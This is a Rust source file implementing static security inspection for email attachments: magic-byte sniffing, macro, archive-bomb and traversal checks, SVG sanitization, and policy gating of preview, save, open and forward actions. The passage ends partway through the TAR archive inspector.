//! Attachment security inspection, static threat detection, SVG sanitization,
//! and anti-propagation policy gating.
//!
//! Designed as a defense-in-depth pipeline:
//! 1. Built-in zero-network static heuristics (SHA-256 fingerprinting, magic-byte
//!    sniffing & mismatch detection, Office/PDF/RTF/SVG macro & active-content
//!    detection, JPEG/PNG/GIF trailing-payload steganography checks, ZIP/TAR
//!    bomb & traversal detection).
//! 2. Pluggable [`crate::extensions::AttachmentSecurityInspectorRegistration`]
//!    hooks so external antivirus (ClamAV/YARA/EDR), deep statistical
//!    steganography detectors, or CDR (Content Disarm & Reconstruction) engines
//!    can attach asynchronously and escalate or block actions.
//! 3. Uniform policy evaluation across `Preview`, `Save`, `OpenExternal`, and
//!    `Forward` to curb propagation of macro-laden, stego-carrying, or malicious
//!    files.

use std::io::{Cursor, Read};

use fluxmail_proto::{
    Attachment, AttachmentAction, AttachmentFinding, AttachmentRiskLevel, AttachmentSecurityReport,
    AttachmentThreatKind, StagedProbe,
};
use sha2::{Digest, Sha256};

use crate::{
    attachment_preview::{Codec, decode_text_bytes, tar_stream},
    mail_security::{is_dangerous_attachment, is_dangerous_extension, sanitize_filename},
};

/// Hard cap on archive entries scanned during static inspection.
pub(crate) const MAX_ARCHIVE_ENTRIES: usize = 5_000;
/// Hard cap on any single decompressed entry during preview or inspection (32 MiB).
pub(crate) const MAX_ARCHIVE_ENTRY_BYTES: u64 = 32 * 1024 * 1024;
/// Hard cap on cumulative uncompressed archive bytes (256 MiB).
pub(crate) const MAX_ARCHIVE_TOTAL_BYTES: u64 = 256 * 1024 * 1024;
/// Maximum allowed compression ratio for entries larger than 1 MiB.
const MAX_COMPRESSION_RATIO: u64 = 100;
/// Threshold for flagging unexpected bytes after an image EOF marker.
const STEGO_TRAILING_THRESHOLD: usize = 512;
/// Threshold for flagging oversized PNG text/private chunks.
const PNG_SUSPICIOUS_CHUNK_BYTES: usize = 64 * 1024;
/// What is read of all the relationship parts of one archive, packed and
/// unpacked together: any number of them may name one piece of data.
const MAX_RELS_BYTES: u64 = 8 * 1024 * 1024;
/// How far a TAR is unpacked: the files in it, and a header and padding for
/// each.
pub(crate) const MAX_TAR_BYTES: u64 = MAX_ARCHIVE_TOTAL_BYTES + 8 * 1024 * 1024;

/// The detector of the finding that stands for an inspector of an extension
/// that failed or never answered.
pub(crate) const UNINSPECTED: &str = "builtin.uninspected";

/// Why `finding` was raised, in the language shown. An inspector of an
/// extension speaks for itself.
pub(crate) fn finding_text(finding: &AttachmentFinding) -> String {
    match finding.detector.as_str() {
        "builtin.filename.hidden_characters" => {
            nsh_core::t!("mail.reader.threat.hidden_characters")
        }
        "builtin.filename.double_extension" => {
            nsh_core::t!("mail.reader.threat.double_extension")
        }
        "builtin.extension" => nsh_core::t!("mail.reader.threat.executable"),
        "builtin.macro" => nsh_core::t!("mail.reader.threat.macro_format"),
        "builtin.magic.executable" => nsh_core::t!("mail.reader.threat.program"),
        "builtin.magic.disguised" => nsh_core::t!("mail.reader.threat.disguised"),
        "builtin.magic.mismatch" => nsh_core::t!("mail.reader.threat.mismatch"),
        "builtin.archive.entries" | "builtin.tar.entries" => {
            nsh_core::t!("mail.reader.threat.archive_entries")
        }
        "builtin.archive.traversal" | "builtin.tar.traversal" => {
            nsh_core::t!("mail.reader.threat.archive_traversal")
        }
        "builtin.archive.size" | "builtin.tar.size" => {
            nsh_core::t!("mail.reader.threat.archive_size")
        }
        "builtin.archive.executable" | "builtin.tar.executable" => {
            nsh_core::t!("mail.reader.threat.archive_executable")
        }
        "builtin.archive.encrypted" => nsh_core::t!("mail.reader.threat.archive_encrypted"),
        "builtin.ooxml_macro" | "builtin.ole2_macro" => {
            nsh_core::t!("mail.reader.threat.macro")
        }
        "builtin.ooxml_rels" => nsh_core::t!("mail.reader.threat.external_template"),
        "builtin.pdf.active" => nsh_core::t!("mail.reader.threat.pdf_active"),
        "builtin.pdf.actions" => nsh_core::t!("mail.reader.threat.pdf_actions"),
        "builtin.rtf" => nsh_core::t!("mail.reader.threat.rtf_objects"),
        "builtin.svg.script" => nsh_core::t!("mail.reader.threat.svg_script"),
        "builtin.svg.links" => nsh_core::t!("mail.reader.threat.svg_links"),
        "builtin.stego.chunk" => nsh_core::t!("mail.reader.threat.large_metadata"),
        "builtin.stego.payload" => nsh_core::t!("mail.reader.threat.hidden_payload"),
        "builtin.stego.trailing" => nsh_core::t!("mail.reader.threat.trailing_data"),
        UNINSPECTED => nsh_core::t!("mail.reader.threat.uninspected"),
        _ => finding.summary.clone(),
    }
}

/// Policy decision returned before executing an attachment action.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) enum PolicyDecision {
    /// Proceed directly.
    Allow,
    /// Proceed in read-only/sandboxed mode while surfacing a warning banner.
    Warn,
    /// Require explicit user confirmation before continuing.
    Confirm,
    /// Refuse the operation outright (e.g. confirmed malware or hard policy deny).
    Deny,
}

/// Computes lowercase hex SHA-256 for an attachment's bytes.
pub(crate) fn sha256_hex(bytes: &[u8]) -> String {
    let digest = Sha256::digest(bytes);
    let mut hex = String::with_capacity(digest.len() * 2);
    for byte in digest {
        let hi = byte >> 4;
        let lo = byte & 0x0f;
        hex.push(hex_nibble(hi));
        hex.push(hex_nibble(lo));
    }
    hex
}

fn hex_nibble(n: u8) -> char {
    match n {
        0..=9 => char::from(b'0' + n),
        10..=15 => char::from(b'a' + (n - 10)),
        _ => '0',
    }
}

/// Sniffs a coarse MIME type from leading magic bytes.
pub(crate) fn sniff_magic_mime(bytes: &[u8]) -> Option<&'static str> {
    if bytes.len() >= 2 && bytes.starts_with(b"MZ") {
        return Some("application/x-dosexec");
    }
    if bytes.starts_with(b"\x7FELF") {
        return Some("application/x-elf");
    }
    if bytes.len() >= 4
        && matches!(
            bytes.get(0..4),
            Some([0xFE, 0xED, 0xFA, 0xCE])
                | Some([0xCE, 0xFA, 0xED, 0xFE])
                | Some([0xFE, 0xED, 0xFA, 0xCF])
                | Some([0xCF, 0xFA, 0xED, 0xFE])
                | Some([0xCA, 0xFE, 0xBA, 0xBE])
        )
    {
        return Some("application/x-mach-binary");
    }
    if bytes.starts_with(b"%PDF-") {
        return Some("application/pdf");
    }
    if bytes.starts_with(b"\x89PNG\r\n\x1A\n") {
        return Some("image/png");
    }
    if bytes.starts_with(&[0xFF, 0xD8, 0xFF]) {
        return Some("image/jpeg");
    }
    if bytes.starts_with(b"GIF87a") || bytes.starts_with(b"GIF89a") {
        return Some("image/gif");
    }
    if bytes.len() >= 12 && bytes.starts_with(b"RIFF") {
        if bytes.get(8..12) == Some(b"WEBP") {
            return Some("image/webp");
        }
        if bytes.get(8..12) == Some(b"WAVE") {
            return Some("audio/wav");
        }
        if bytes.get(8..12) == Some(b"AVI ") {
            return Some("video/x-msvideo");
        }
    }
    if bytes.starts_with(b"BM") && bytes.len() >= 14 {
        return Some("image/bmp");
    }
    if bytes.starts_with(b"II*\0") || bytes.starts_with(b"MM\0*") {
        return Some("image/tiff");
    }
    if bytes.starts_with(&[0x00, 0x00, 0x01, 0x00]) && bytes.len() >= 6 {
        return Some("image/x-icon");
    }
    if bytes.len() >= 12
        && bytes.get(4..8) == Some(b"ftyp")
        && let Some(brand) = bytes.get(8..12)
    {
        return match brand {
            b"heic" | b"heix" | b"hevc" | b"hevx" | b"mif1" | b"msf1" => Some("image/heic"),
            b"avif" | b"avis" => Some("image/avif"),
            b"M4A " | b"M4B " => Some("audio/mp4"),
            b"qt  " => Some("video/quicktime"),
            _ => Some("video/mp4"),
        };
    }
    if bytes.starts_with(&[0x1A, 0x45, 0xDF, 0xA3]) {
        return Some("video/webm");
    }
    if bytes.starts_with(b"ID3")
        || (bytes.len() >= 2
            && bytes.first() == Some(&0xFF)
            && matches!(bytes.get(1), Some(0xFB | 0xF3 | 0xF2)))
    {
        return Some("audio/mpeg");
    }
    if bytes.starts_with(b"fLaC") {
        return Some("audio/flac");
    }
    if bytes.starts_with(b"OggS") {
        return Some("audio/ogg");
    }
    if bytes.starts_with(b"PK\x03\x04") || bytes.starts_with(b"PK\x05\x06") {
        return Some("application/zip");
    }
    if bytes.starts_with(&[0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1]) {
        return Some("application/x-ole-storage");
    }
    if bytes.starts_with(b"{\\rtf") {
        return Some("application/rtf");
    }
    if bytes.starts_with(&[0x1F, 0x8B]) {
        return Some("application/gzip");
    }
    if bytes.starts_with(b"7z\xBC\xAF\x27\x1C") {
        return Some("application/x-7z-compressed");
    }
    if bytes.starts_with(b"BZh") && bytes.get(4..10) == Some(b"1AY&SY") {
        return Some("application/x-bzip2");
    }
    if bytes.starts_with(b"\xFD7zXZ\0") {
        return Some("application/x-xz");
    }
    if bytes.starts_with(&[0x28, 0xB5, 0x2F, 0xFD]) {
        return Some("application/zstd");
    }
    if bytes.starts_with(b"8BPS\0\x01") {
        return Some("image/vnd.adobe.photoshop");
    }
    if bytes.starts_with(b"qoif") {
        return Some("image/qoi");
    }
    if bytes.starts_with(b"Rar!\x1A\x07") {
        return Some("application/vnd.rar");
    }
    if bytes.len() >= 263 && bytes.get(257..262) == Some(b"ustar") {
        return Some("application/x-tar");
    }
    if bytes.starts_with(b"#!") {
        return Some("text/x-shellscript");
    }
    let head = bytes.get(..bytes.len().min(512)).unwrap_or(bytes);
    if let Ok(text) = std::str::from_utf8(head) {
        let trimmed = text.trim_start_matches('\u{FEFF}').trim_start();
        let lower = trimmed.to_ascii_lowercase();
        if lower.starts_with("<svg") || (lower.starts_with("<?xml") && lower.contains("<svg")) {
            return Some("image/svg+xml");
        }
        if lower.starts_with("<!doctype html") || lower.starts_with("<html") {
            return Some("text/html");
        }
        if lower.starts_with("begin:vcalendar") {
            return Some("text/calendar");
        }
        if lower.starts_with("begin:vcard") {
            return Some("text/vcard");
        }
    }
    None
}

/// Runs fast metadata-only security checks before downloading any bytes.
pub(crate) fn inspect_attachment_metadata(attachment: &Attachment) -> AttachmentSecurityReport {
    let mut report = AttachmentSecurityReport::default();
    let safe = sanitize_filename(attachment.name.as_deref(), "");
    if safe.spoofed {
        report.push(AttachmentFinding {
            kind: AttachmentThreatKind::SpoofedFilename,
            level: AttachmentRiskLevel::HighRisk,
            detector: "builtin.filename.hidden_characters".to_owned(),
            summary: "Filename contains hidden bidirectional/control spoofing characters."
                .to_owned(),
            detail: attachment.name.clone(),
        });
    }
    if has_deceptive_double_extension(&safe.name) {
        report.push(AttachmentFinding {
            kind: AttachmentThreatKind::SpoofedFilename,
            level: AttachmentRiskLevel::HighRisk,
            detector: "builtin.filename.double_extension".to_owned(),
            summary: "Filename uses a deceptive double extension disguising an executable/script."
                .to_owned(),
            detail: Some(safe.name.clone()),
        });
    }
    let ext = file_extension(Some(&safe.name));
    if is_dangerous_attachment(attachment) {
        report.push(AttachmentFinding {
            kind: AttachmentThreatKind::ExecutableOrScript,
            level: AttachmentRiskLevel::HighRisk,
            detector: "builtin.extension".to_owned(),
            summary: "Executable, script, disk image, or installer file type.".to_owned(),
            detail: ext.clone(),
        });
    }
    if is_macro_enabled_ext(ext.as_deref())
        || attachment
            .mime_type
            .to_ascii_lowercase()
            .contains("macroenabled")
    {
        report.push(AttachmentFinding {
            kind: AttachmentThreatKind::ActiveMacro,
            level: AttachmentRiskLevel::HighRisk,
            detector: "builtin.macro".to_owned(),
            summary: "Macro-enabled Office document format.".to_owned(),
            detail: ext,
        });
    }
    report
}

/// Runs full static security inspection over an attachment's metadata and bytes.
///
/// `is_partial` should be `true` when `bytes` is only a prefix/range slice so
/// EOF-dependent checks (like trailing stego or full ZIP central directory)
/// are skipped rather than emitting false positives.
pub(crate) fn inspect_attachment_bytes(
    attachment: &Attachment,
    bytes: &[u8],
    is_partial: bool,
) -> AttachmentSecurityReport {
    let Inspection {
        mut report,
        payload,
        image,
    } = classify(attachment, bytes);
    if !is_partial {
        report.sha256 = Some(sha256_hex(bytes));
    }
    match payload {
        Payload::Zip(ext) if !is_partial => {
            inspect_zip_security(bytes, ext.as_deref(), &mut report)
        }
        Payload::Ole => inspect_ole2_macros(bytes, &mut report),
        Payload::Pdf => inspect_pdf_security(bytes, &mut report),
        Payload::Rtf => inspect_rtf_security(bytes, &mut report),
        Payload::Svg => inspect_svg_security(bytes, &mut report),
        Payload::Tar(codec) if !is_partial => inspect_tar_security(bytes, codec, &mut report),
        Payload::Zip(_) | Payload::Tar(_) | Payload::OtherArchive | Payload::Simple => {}
    }
    if !is_partial && let Some(check) = image {
        check(bytes, &mut report);
    }
    report
}

/// Only immutable engine snapshots carry a complete digest. Never pass a
/// prefix to a payload detector or to an extension as the entire attachment.
pub(crate) fn inspect_staged_probe(
    attachment: &Attachment,
    probe: &StagedProbe,
) -> Option<AttachmentSecurityReport> {
    if attachment.size != probe.size
        || u64::try_from(probe.prefix.0.len()) != Ok(probe.size.min(512))
        || probe.sha256.len() != 64
        || !probe.sha256.bytes().all(|b| b.is_ascii_hexdigit())
    {
        return None;
    }
    let Inspection {
        mut report,
        payload: Payload::Simple,
        image: None,
    } = classify(attachment, &probe.prefix.0)
    else {
        return None;
    };
    report.sha256 = Some(probe.sha256.clone());
    Some(report)
}

enum Payload {
    Simple,
    Zip(Option<String>),
    Ole,
    Pdf,
    Rtf,
    Svg,
    Tar(Option<Codec>),
    OtherArchive,
}

type ImageCheck = fn(&[u8], &mut AttachmentSecurityReport);

struct Inspection {
    report: AttachmentSecurityReport,
    payload: Payload,
    image: Option<ImageCheck>,
}

/// Magic sniffing needs at most 512 bytes. Keep independent image checks even
/// if the extension or declaration also selects a different payload detector.
fn classify(attachment: &Attachment, bytes: &[u8]) -> Inspection {
    let mut report = inspect_attachment_metadata(attachment);
    let detected = sniff_magic_mime(bytes);
    report.detected_mime = detected.map(str::to_owned);

    let safe = sanitize_filename(attachment.name.as_deref(), "");
    let ext = file_extension(Some(&safe.name));
    let declared_mime = attachment.mime_type.to_ascii_lowercase();

    if let Some(magic) = detected {
        check_type_mismatch(magic, &declared_mime, ext.as_deref(), &mut report);
    }

    // What is packed may be a TAR, whatever its name says.
    let codec = match detected {
        Some("application/gzip") => Some(Codec::Gzip),
        Some("application/x-bzip2") => Some(Codec::Bzip2),
        Some("application/x-xz") => Some(Codec::Xz),
        Some("application/zstd") => Some(Codec::Zstd),
        _ => None,
    };

    // Macro / active payload checks by real or declared format.
    let payload = if detected == Some("application/zip") || is_zip_based_ext(ext.as_deref()) {
        Payload::Zip(ext)
    } else if detected == Some("application/x-ole-storage") || is_ole_ext(ext.as_deref()) {
        Payload::Ole
    } else if detected == Some("application/pdf")
        || declared_mime == "application/pdf"
        || ext.as_deref() == Some("pdf")
    {
        Payload::Pdf
    } else if detected == Some("application/rtf") || ext.as_deref() == Some("rtf") {
        Payload::Rtf
    } else if detected == Some("image/svg+xml")
        || declared_mime == "image/svg+xml"
        || ext.as_deref() == Some("svg")
    {
        Payload::Svg
    } else if detected == Some("application/x-tar")
        || codec.is_some()
        || matches!(ext.as_deref(), Some("tar" | "tgz" | "gz"))
    {
        Payload::Tar(codec)
    } else if matches!(
        detected,
        Some("application/x-7z-compressed" | "application/vnd.rar")
    ) || matches!(ext.as_deref(), Some("7z" | "rar"))
    {
        Payload::OtherArchive
    } else {
        Payload::Simple
    };

    Inspection {
        report,
        payload,
        image: match detected {
            Some("image/jpeg") => Some(inspect_jpeg_stego),
            Some("image/png") => Some(inspect_png_stego),
            Some("image/gif") => Some(inspect_gif_stego),
            _ => None,
        },
    }
}

/// Evaluates whether `action` may proceed under the current security report.
pub(crate) fn evaluate_action(
    report: &AttachmentSecurityReport,
    action: AttachmentAction,
) -> PolicyDecision {
    match action {
        AttachmentAction::Preview => {
            if report.block_preview || report.level >= AttachmentRiskLevel::Blocked {
                PolicyDecision::Deny
            } else if report.has_warnings() {
                PolicyDecision::Warn
            } else {
                PolicyDecision::Allow
            }
        }
        AttachmentAction::OpenExternal => {
            if report.block_external_open || report.level >= AttachmentRiskLevel::Blocked {
                PolicyDecision::Deny
            } else if report.level >= AttachmentRiskLevel::Suspicious {
                PolicyDecision::Confirm
            } else {
                PolicyDecision::Allow
            }
        }
        AttachmentAction::Save => {
            if report.level >= AttachmentRiskLevel::HighRisk {
                PolicyDecision::Confirm
            } else {
                PolicyDecision::Allow
            }
        }
        AttachmentAction::Forward => {
            if report.block_forward || report.level >= AttachmentRiskLevel::Blocked {
                PolicyDecision::Deny
            } else if report.strip_recommended || report.level >= AttachmentRiskLevel::HighRisk {
                PolicyDecision::Confirm
            } else if report.level >= AttachmentRiskLevel::Suspicious {
                PolicyDecision::Warn
            } else {
                PolicyDecision::Allow
            }
        }
    }
}

const SVG_NAMESPACE: &str = "http://www.w3.org/2000/svg";
const XLINK_NAMESPACE: &str = "http://www.w3.org/1999/xlink";
const XML_NAMESPACE: &str = "http://www.w3.org/XML/1998/namespace";

/// Produces a sanitized SVG document stripped of `<script>`, `<foreignObject>`,
/// active event handlers (`on*`), and external network references, and of
/// what drawing programs add for themselves.
pub(crate) fn sanitize_svg(raw: &str) -> Result<String, String> {
    let doc = roxmltree::Document::parse(raw).map_err(|err| err.to_string())?;
    let root = doc.root_element();
    if !root.tag_name().name().eq_ignore_ascii_case("svg") || !is_svg_element(root) {
        return Err("root element is not <svg>".to_owned());
    }
    let mut out = String::with_capacity(raw.len().min(64 * 1024));
    write_sanitized_svg_node(root, &mut out, 0)?;
    Ok(out)
}

const MAX_SVG_DEPTH: usize = 64;

fn is_svg_element(node: roxmltree::Node<'_, '_>) -> bool {
    matches!(node.tag_name().namespace(), None | Some(SVG_NAMESPACE))
}

fn write_sanitized_svg_node(
    node: roxmltree::Node<'_, '_>,
    out: &mut String,
    depth: usize,
) -> Result<(), String> {
    if depth > MAX_SVG_DEPTH {
        return Err("SVG nesting exceeds safety limit".to_owned());
    }
    if node.is_text() {
        if let Some(text) = node.text() {
            push_xml_escaped(out, text);
        }
        return Ok(());
    }
    if !node.is_element() || !is_svg_element(node) {
        return Ok(());
    }
    let name = node.tag_name().name();
    let lower = name.to_ascii_lowercase();
    if matches!(
        lower.as_str(),
        "script"
            | "foreignobject"
            | "iframe"
            | "object"
            | "embed"
            | "audio"
            | "video"
            | "animate"
            | "animatemotion"
            | "animatetransform"
            | "set"
            | "handler"
            | "listener"
    ) {
        return Ok(());
    }
    // Only allow simple valid XML element names.
    if !name
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | ':'))
    {
        return Ok(());
    }

    out.push('<');
    out.push_str(name);
    if depth == 0 {
        out.push_str(&format!(
            r#" xmlns="{SVG_NAMESPACE}" xmlns:xlink="{XLINK_NAMESPACE}""#
        ));
    }
    for attr in node.attributes() {
        // Without its prefix, a program's own attribute may repeat one of
        // SVG's: no reader takes such a file.
        let prefix = match attr.namespace() {
            None => "",
            Some(XLINK_NAMESPACE) => "xlink:",
            Some(XML_NAMESPACE) => "xml:",
            Some(_) => continue,
        };
        let attr_name = attr.name();
        let attr_lower = attr_name.to_ascii_lowercase();
        if attr_lower.starts_with("on") {
            continue;
        }
        let val = attr.value();
        let val_trimmed = val.trim();
        let val_lower = val_trimmed.to_ascii_lowercase();
        if matches!(attr_lower.as_str(), "href" | "xlink:href" | "src") {
            // Only permit internal fragment references like `#grad1`.
            if !val_trimmed.starts_with('#') {
                continue;
            }
        }
        if val_lower.contains("javascript:")
            || val_lower.contains("vbscript:")
            || (val_lower.contains("url(") && !is_local_fragment_css_url(&val_lower))
            || val_lower.contains("http://")
            || val_lower.contains("https://")
        {
            continue;
        }
        out.push(' ');
        out.push_str(prefix);
        out.push_str(attr_name);
        out.push_str("=\"");
        push_xml_escaped(out, val);
        out.push('"');
    }

    if !node.has_children() {
        out.push_str("/>");
        return Ok(());
    }
    out.push('>');
    if lower == "style" {
        // Strip `@import` and remote `url(...)` inside inline `<style>`.
        if let Some(css) = node.text() {
            let safe_css = sanitize_svg_css(css);
            push_xml_escaped(out, &safe_css);
        }
    } else {
        for child in node.children() {
            write_sanitized_svg_node(child, out, depth + 1)?;
        }
    }
    out.push_str("</");
    out.push_str(name);
    out.push('>');
    Ok(())
}

fn is_local_fragment_css_url(val_lower: &str) -> bool {
    let mut rest = val_lower;
    while let Some(pos) = rest.find("url(") {
        let after = rest.get(pos + 4..).unwrap_or_default().trim_start();
        let unquoted = after.trim_start_matches(['\'', '"']).trim_start();
        if !unquoted.starts_with('#') {
            return false;
        }
        rest = after;
    }
    true
}

fn sanitize_svg_css(css: &str) -> String {
    let mut cleaned = String::with_capacity(css.len());
    for line in css.lines() {
        let lower = line.to_ascii_lowercase();
        if lower.contains("@import")
            || lower.contains("http://")
            || lower.contains("https://")
            || lower.contains("javascript:")
            || (lower.contains("url(") && !is_local_fragment_css_url(&lower))
        {
            continue;
        }
        cleaned.push_str(line);
        cleaned.push('\n');
    }
    cleaned
}

fn push_xml_escaped(out: &mut String, input: &str) {
    for ch in input.chars() {
        match ch {
            '&' => out.push_str("&amp;"),
            '<' => out.push_str("&lt;"),
            '>' => out.push_str("&gt;"),
            '"' => out.push_str("&quot;"),
            '\'' => out.push_str("&apos;"),
            _ => out.push(ch),
        }
    }
}

fn check_type_mismatch(
    magic: &str,
    declared_mime: &str,
    ext: Option<&str>,
    report: &mut AttachmentSecurityReport,
) {
    let magic_is_exec = matches!(
        magic,
        "application/x-dosexec"
            | "application/x-elf"
            | "application/x-mach-binary"
            | "text/x-shellscript"
    );
    let claims_benign = matches!(
        ext,
        Some(
            "pdf"
                | "png"
                | "jpg"
                | "jpeg"
                | "gif"
                | "webp"
                | "svg"
                | "txt"
                | "md"
                | "csv"
                | "docx"
                | "xlsx"
                | "pptx"
                | "doc"
                | "xls"
                | "ppt"
                | "mp3"
                | "mp4"
        )
    ) || declared_mime.starts_with("image/")
        || declared_mime == "application/pdf";

    if magic_is_exec {
        report.push(AttachmentFinding {
            kind: AttachmentThreatKind::ExecutableOrScript,
            level: AttachmentRiskLevel::HighRisk,
            detector: "builtin.magic.executable".to_owned(),
            summary: format!("Binary/script header detected ({magic})."),
            detail: Some(magic.to_owned()),
        });
        if claims_benign {
            report.push(AttachmentFinding {
                kind: AttachmentThreatKind::TypeMismatch,
                level: AttachmentRiskLevel::HighRisk,
                detector: "builtin.magic.disguised".to_owned(),
                summary: format!(
                    "Disguised executable: content is {magic} despite extension/MIME."
                ),
                detail: Some(format!("declared={declared_mime}, ext={ext:?}")),
            });
        }
        return;
    }

    let mismatch = match ext {
        Some("pdf") => magic != "application/pdf",
        Some("png") => magic != "image/png",
        Some("jpg" | "jpeg") => magic != "image/jpeg",
        Some("gif") => magic != "image/gif",
        Some("webp") => magic != "image/webp",
        Some("svg") => magic != "image/svg+xml",
        Some("docx" | "xlsx" | "pptx" | "odt" | "ods" | "epub" | "ofd" | "zip") => {
            magic != "application/zip"
        }
        _ => false,
    };

    if mismatch {
        let level = if magic == "text/html" {
            AttachmentRiskLevel::HighRisk
        } else {
            AttachmentRiskLevel::Suspicious
        };
        report.push(AttachmentFinding {
            kind: AttachmentThreatKind::TypeMismatch,
            level,
            detector: "builtin.magic.mismatch".to_owned(),
            summary: format!("File header ({magic}) does not match extension."),
            detail: ext.map(|e| format!(".{e} vs {magic}")),
        });
    }
}

fn inspect_zip_security(bytes: &[u8], ext: Option<&str>, report: &mut AttachmentSecurityReport) {
    let cursor = Cursor::new(bytes);
    let Ok(mut archive) = zip::ZipArchive::new(cursor) else {
        return;
    };
    let count = archive.len();
    if count > MAX_ARCHIVE_ENTRIES {
        report.push(AttachmentFinding {
            kind: AttachmentThreatKind::ArchiveHazard,
            level: AttachmentRiskLevel::HighRisk,
            detector: "builtin.archive.entries".to_owned(),
            summary: format!(
                "Archive contains too many entries ({count} > {MAX_ARCHIVE_ENTRIES})."
            ),
            detail: None,
        });
        report.block_preview = true;
        return;
    }

    let mut total_uncompressed: u64 = 0;
    let mut has_encrypted = false;
    let mut nested_danger: Option<String> = None;
    let mut macro_entry: Option<String> = None;
    let mut external_rel: Option<String> = None;
    let mut rels_left = MAX_RELS_BYTES;
    let is_office = matches!(
        ext,
        Some("docx" | "docm" | "xlsx" | "xlsm" | "pptx" | "pptm" | "odt" | "ods" | "ofd")
    );

    for idx in 0..count {
        let Ok(file) = archive.by_index_raw(idx) else {
            // A relationship part that cannot be reached cannot be read.
            if external_rel.is_none()
                && let Some(name) = archive.name_for_index(idx)
                && is_relationships(&entry_path(name))
            {
                external_rel = Some(name.to_owned());
            }
            continue;
        };
        let raw_name = file.name().to_owned();
        if is_traversal_path(&raw_name) {
            report.push(AttachmentFinding {
                kind: AttachmentThreatKind::ArchiveHazard,
                level: AttachmentRiskLevel::HighRisk,
                detector: "builtin.archive.traversal".to_owned(),
                summary: "Archive contains path-traversal entry.".to_owned(),
                detail: Some(raw_name.clone()),
            });
            report.block_preview = true;
        }
        if file.encrypted() {
            has_encrypted = true;
        }
        let uncomp = file.size();
        let comp = file.compressed_size();
        total_uncompressed = total_uncompressed.saturating_add(uncomp);
        if uncomp > MAX_ARCHIVE_ENTRY_BYTES
            || total_uncompressed > MAX_ARCHIVE_TOTAL_BYTES
            || (uncomp > 1024 * 1024 && comp > 0 && uncomp / comp > MAX_COMPRESSION_RATIO)
        {
            report.push(AttachmentFinding {
                kind: AttachmentThreatKind::ArchiveHazard,
                level: AttachmentRiskLevel::HighRisk,
                detector: "builtin.archive.size".to_owned(),
                summary: "Potential decompression bomb (excessive size or compression ratio)."
                    .to_owned(),
                detail: Some(raw_name.clone()),
            });
            report.block_preview = true;
            return;
        }

        let lower = entry_path(&raw_name);
        if lower.ends_with("vbaproject.bin")
            || lower.ends_with("vbadata.xml")
            || lower.contains("/macrosheets/")
            || lower.contains("/activex/")
            || lower.starts_with("macros/")
        {
            macro_entry.get_or_insert_with(|| raw_name.clone());
        }

        if !is_office {
            let entry_ext = file_extension(Some(&raw_name));
            if entry_ext.as_deref().is_some_and(is_dangerous_entry)
                || is_macro_enabled_ext(entry_ext.as_deref())
                || has_deceptive_double_extension(&raw_name)
            {
                nested_danger.get_or_insert_with(|| raw_name.clone());
            }
        }
        drop(file);

        // Inspect OOXML relationship files for external templates / targets.
        if external_rel.is_none()
            && is_relationships(&lower)
            && match archive.by_index(idx) {
                Ok(part) => loads_from_outside(part, &mut rels_left),
                Err(_) => true,
            }
        {
            external_rel = Some(raw_name);
        }
    }

    if let Some(entry) = macro_entry {
        report.push(AttachmentFinding {
            kind: AttachmentThreatKind::ActiveMacro,
            level: AttachmentRiskLevel::HighRisk,
            detector: "builtin.ooxml_macro".to_owned(),
            summary: "Embedded VBA/ActiveX macro payload detected inside archive.".to_owned(),
            detail: Some(entry),
        });
    }
    if let Some(rel) = external_rel {
        report.push(AttachmentFinding {
            kind: AttachmentThreatKind::ExternalReference,
            level: AttachmentRiskLevel::HighRisk,
            detector: "builtin.ooxml_rels".to_owned(),
            summary: "Document references an external remote template or OLE target.".to_owned(),
            detail: Some(rel),
        });
    }
    if let Some(entry) = nested_danger {
        report.push(AttachmentFinding {
            kind: AttachmentThreatKind::ArchiveHazard,
            level: AttachmentRiskLevel::HighRisk,
            detector: "builtin.archive.executable".to_owned(),
            summary: "Archive contains an executable, script, or macro-enabled file.".to_owned(),
            detail: Some(entry),
        });
    }
    if has_encrypted {
        report.push(AttachmentFinding {
            kind: AttachmentThreatKind::ArchiveHazard,
            level: AttachmentRiskLevel::Suspicious,
            detector: "builtin.archive.encrypted".to_owned(),
            summary: "Password-protected archive entries cannot be inspected statically."
                .to_owned(),
            detail: None,
        });
    }
}

/// The path of an archive entry as it is matched: some tools write `\` between
/// folders.
fn entry_path(name: &str) -> String {
    let mut path = name.replace('\\', "/");
    path.make_ascii_lowercase();
    path
}

fn is_relationships(path: &str) -> bool {
    path.contains("_rels/") && path.ends_with(".rels")
}

/// Whether a relationship part makes opening its document load something from
/// elsewhere. One that cannot be read, or is more than is `left` to read of
/// them all, is taken to.
fn loads_from_outside(part: zip::read::ZipFile<'_, impl Read>, left: &mut u64) -> bool {
    let Some(room) = left.checked_sub(part.compressed_size()) else {
        return true;
    };
    let mut rels = Vec::new();
    // Reading to the end is what checks the CRC.
    if part
        .take(room.saturating_add(1))
        .read_to_end(&mut rels)
        .is_err()
    {
        return true;
    }
    let Some(rest) = u64::try_from(rels.len())
        .ok()
        .and_then(|read| room.checked_sub(read))
    else {
        return true;
    };
    *left = rest;
    let (xml, _) = decode_text_bytes(&rels, false);
    let Ok(document) = roxmltree::Document::parse(&xml) else {
        return true;
    };
    document.descendants().any(|node| {
        node.tag_name().name() == "Relationship"
            && node.attribute("TargetMode") == Some("External")
            && node.attribute("Type").is_some_and(|kind| {
                [
                    "attachedTemplate",
                    "oleObject",
                    "externalLink",
                    "frame",
                    "subDocument",
                ]
                .iter()
                .any(|loaded| kind.contains(loaded))
            })
    })
}

fn inspect_tar_security(bytes: &[u8], codec: Option<Codec>, report: &mut AttachmentSecurityReport) {
    let Ok(mut reader) = tar_stream(bytes, codec) else {
        return;
    };
    let mut archive = tar::Archive::new(&mut reader);
    let Ok(entries) = archive.entries() else {
        return;
    };
    let mut count = 0usize;
    let mut total_bytes = 0u64;
    let mut nested_danger: Option<String> = None;

    for entry in entries {
        count = count.saturating_add(1);
        if count > MAX_ARCHIVE_ENTRIES {
            report.push(AttachmentFinding {
                kind: AttachmentThreatKind::ArchiveHazard,
                level: AttachmentRiskLevel::HighRisk,
                detector: "builtin.tar.entries".to_owned(),
                summary: format!("TAR archive exceeds entry limit ({MAX_ARCHIVE_ENTRIES})."),
                detail: None,
            });
            report.block_preview = true;
            return;
        }
        let Ok(entry) = entry else {
            break;
        };
        let path_str = entry
            .path()
            .ok()
            .map(|p| p.to_string_lossy().into_owned())
            .unwrap_or_default();
        if is_traversal_path(&path_str) {
